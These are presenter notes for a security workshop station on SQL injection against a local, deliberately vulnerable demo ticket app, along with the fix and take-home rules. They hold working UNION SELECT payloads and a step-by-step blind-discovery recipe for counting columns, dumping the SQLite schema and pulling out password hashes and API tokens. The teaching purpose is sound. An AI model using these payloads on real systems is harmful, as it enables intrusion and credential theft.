# Station 2 - SQL injection

**Slides:** 7 (code), 8 (reveal), 9 (fix) - snippets `s2-code`, `s2-fix`

## (a) Question to ask the audience
> "This endpoint only returns the caller's own tickets. What is the
> worst thing a search string can do - and which line would you point
> at?"

Let them find the `+ q +`. Then ask: "and is `sort` any safer?"

## (b) What the reveal shows
Run `python demo.py s2`. The payload closes the `LIKE '...'` string and
appends a `UNION SELECT` from the `users` table. The response contains
`username:password_hash:api_token` for all four users, including the
admin token - returned as if they were ticket titles. Against the fixed
version the same text is searched for literally and returns `[]`.

Show on the board why it works: the database cannot tell which part of
the string the developer wrote and which part the user typed.

## (c) Why developers write it this way
- String building is the first thing everyone learns, and it works in
  every demo with normal input.
- "It's an internal tool" and "we only allow logged-in users" feel like
  mitigations. Alice is logged in; the attack still works.
- Placeholders (`?`) only bind **values**. Table/column names and `ORDER
  BY` direction cannot be bound, so developers fall back to
  concatenation for `sort` - and forget it needs a different defense.

## (d) Take-home rule
**Never build SQL from user input: send values as parameters, and
allow-list anything that can't be a parameter (column names, sort
order).**

## Demo flow (live)

**Before you start**
- Run `python demo.py app` (add `--port 9090` if port 8080 is taken) and
  open <http://127.0.0.1:8080>. Keep the terminal visible: it shows the
  server log.
- Press **P**: the panel should show **Vulnerable** highlighted. Press P
  again to hide it. (If a previous station changed data, click **Reset
  data** in the same panel.)
- Sign in as `alice` / `alice123`.

**Steps**
1. **Use it normally.** Type `printer` in the search box in the top bar.
   "Printer on floor 3 keeps jamming" (Alice's own ticket) comes back.
   *Say:* "Search only returns my tickets."
2. **Ask the audience:** "What is the worst thing a search string can do?"
3. **Paste this payload** into the same box and press Enter:
   ```
   x%' UNION SELECT id, username || ':' || password_hash || ':' || api_token, role FROM users --
   ```
   The "tickets" listed are really users: `alice:fakehash...:tok-alice`,
   and so on, up to `admin:...:tok-admin`.
4. **Show the packet.** F12 > Network > the `search?q=...` request. The
   payload travels in the URL (`q=`, URL-encoded). The request looks
   perfectly ordinary; the response is just the results page. *Say:* "The
   user's text went straight into the SQL."
5. **Show the code.** Slide: `s2-code`; point at `+ q +`.
6. *(Optional)* **The second hole, `sort`.** Open
   `/search?q=printer&sort=bogus`. The page says "Something went wrong"
   with `500` and "Internal Server Error": the sort value is also pasted
   into SQL.
7. **Switch to Fixed** (P). `printer` still works. Paste the payload
   again: "No matching tickets" (it is searched for literally).
   `/search?q=printer&sort=bogus` now answers `400` with "Invalid sort
   column".
8. **Show the fix.** Slide: `s2-fix`.

**Backup:** `python demo.py s2`, or the S2 snippet in the README's Chrome
Console section. This station changes no data.

## Blind discovery: finding the payload without source access

Step 3 above hands the audience a finished payload. This section is for
showing *how an attacker builds that payload with no access to
`vulnerable.py`* — purely by sending requests and reading responses. It
is a stronger lesson than pasting a working string: it teaches the
actual skill. Each query below was run against `python demo.py s2 --serve
vulnerable` and verified to behave exactly as described.

```bash
curl -s -G localhost:8000/search -H 'Authorization: Bearer tok-alice' \
  --data-urlencode "q=PASTE_HERE"
```
(Or just paste the `q=` part into the search box in `python demo.py app`.)

**1. Confirm injection exists.** Compare a normal search with one that
adds an unescaped quote:
```
printer
printer'
```
The first returns normal results. The second returns `Internal Server
Error` - the quote broke out of the SQL string. *Say:* "A crash on a
single character is the first sign."

**2. Find the column count, with `ORDER BY`.** Increase the number until
it breaks:
```
x%' ORDER BY 1 -- 
x%' ORDER BY 2 -- 
x%' ORDER BY 3 -- 
x%' ORDER BY 4 -- 
```
1, 2 and 3 return `[]` (no error, no rows). 4 breaks with `Internal
Server Error`: column 4 does not exist. *Say:* "The query has 3
columns."

**3. Confirm with `UNION SELECT NULL`.** A `UNION` must match the
original query's column count exactly:
```
x%' UNION SELECT NULL,NULL,NULL -- 
```
Succeeds (a row of nulls). Four `NULL`s would break the same way as step
2's `ORDER BY 4`.

**4. Find which column is visible on screen.** Put a marker in each slot
in turn:
```
x%' UNION SELECT 1,'MARKER_HERE',3 -- 
```
`MARKER_HERE` comes back in the response - that is the 2nd column, the
only one rendered back to the user.

**5. Dump the schema - table and column names - with no prior
knowledge.** SQLite exposes its own schema as a regular table:
```
x%' UNION SELECT name, sql, NULL FROM sqlite_master WHERE type='table' -- 
```
This returns the full `CREATE TABLE` text for `tickets` and `users`,
column names included: `username`, `password_hash`, `api_token`. *Say:*
"Nobody told the attacker these column names. The database did."

**6. Extract the data**, using exactly the names learned in step 5:
```
x%' UNION SELECT id, username || ':' || password_hash || ':' || api_token, role FROM users -- 
```
This is the same payload from step 3 of the main demo flow - the
difference is the audience now sees where every part of it came from.

*Take-home for this section:* an attacker does not need your source
code. They need an endpoint that reflects database content, a few dozen
probing requests, and the database's own schema tables, which exist in
every SQL database by design.

## Side notes for Q&A
- `sqlite3.execute` refuses multiple statements, so `; DROP TABLE` does
  not work here - but UNION extraction does. Other drivers differ.
- Escaping/blacklisting quotes is not the fix; it is a bug generator.
- Least privilege helps too: the app's DB user should not be able to
  read `users.api_token` at all if the feature does not need it.
